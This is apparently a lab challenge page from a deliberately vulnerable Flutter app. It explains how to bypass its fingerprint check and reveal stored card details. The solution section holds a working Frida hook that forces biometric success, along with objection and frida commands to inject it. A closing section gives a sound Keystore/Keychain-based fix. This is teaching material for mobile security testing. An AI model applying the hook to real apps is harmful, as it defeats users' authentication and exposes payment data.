# Challenge 11: Biometric Authentication Bypass

M3: Insecure Authentication/Authorization | MASVS-AUTH | Advanced

Reveal the full card number and CVV in the Card Vault without a matching fingerprint.

Setup: the device needs a screen lock and an enrolled fingerprint, otherwise the prompt never appears. On the emulator, enroll one under Settings > Security and use `adb -e emu finger touch 1` when it asks you to touch the sensor. You'll also need Frida, either with `frida-server` on a rooted device or, without root, by patching the Frida gadget into the APK (covered in the solution).

<details>
<summary>Hint 1</summary>

All the app gets back from the fingerprint check is `true` or `false`. Can you change which one it gets?

</details>

<details>
<summary>Hint 2</summary>

Open the APK in jadx and find `io.flutter.plugins.localauth.AuthenticationHelper`. Compare what happens when authentication fails and when it succeeds.

</details>

<details>
<summary>Solution</summary>

1. In jadx, `AuthenticationHelper` extends `BiometricPrompt.AuthenticationCallback`. Cancelling the prompt or failing too often ends up in `onAuthenticationError()`. A match ends up in `onAuthenticationSucceeded()`, which ignores the result object it's given. It just reports success back to Dart.
2. So make every error call the success handler. Save this as `biometric_bypass.js`:
   ```javascript
   Java.perform(() => {
     const Helper = Java.use('io.flutter.plugins.localauth.AuthenticationHelper');

     Helper.onAuthenticationError.implementation = function (code, message) {
       console.log(`[+] Biometric error ${code} (${message}), reporting success instead`);
       this.onAuthenticationSucceeded(null);
     };
   });
   ```
3. Start the app with the script. With `frida-server` on a rooted device or emulator:
   ```
   frida -U -f com.schmiemandev.dvfa -l biometric_bypass.js
   ```
   Without root, patch the Frida gadget into the APK first:
   ```
   objection patchapk --source app-release.apk
   adb uninstall com.schmiemandev.dvfa
   adb install app-release.objection.apk
   ```
   Start the app. It waits on a blank screen for Frida to connect. Then run:
   ```
   frida -U -n Gadget -l biometric_bypass.js
   ```
4. Log in, open Card Vault, tap Reveal Card Details and press Cancel on the prompt. The card number, expiry date and CVV appear.

On a jailbroken iPhone, objection's `ios ui biometrics_bypass` does the same thing by hooking `LAContext evaluatePolicy`.

</details>

<details>
<summary>Cause and fix</summary>

The card details are already in the app. The fingerprint check only decides whether to show them, and that decision is a boolean that passes through code an attacker can hook. `local_auth` doesn't use a `CryptoObject`, so nothing ties "success" to an actual fingerprint match.

A fingerprint should unlock a key, not a flag. Encrypt the data with a key in the Android Keystore or iOS Keychain that requires biometric authentication (`setUserAuthenticationRequired(true)` on Android, a `SecAccessControl` with `.biometryCurrentSet` on iOS). The OS only releases the key after a real match, so faking the callback gets the attacker nothing they can decrypt with. Also invalidate the key when new fingerprints are enrolled.

`local_auth` can't do this. `biometric_storage` can:

```dart
import 'package:biometric_storage/biometric_storage.dart';

final store = await BiometricStorage().getStorage(
  'card_details',
  options: StorageFileInitOptions(authenticationRequired: true),
);

// Only decrypts after a real biometric match.
final String? cardDetails = await store.read();
```

For something like a full card number, it's better still to fetch it from the server only after the user has authenticated, instead of keeping it in the app.

</details>
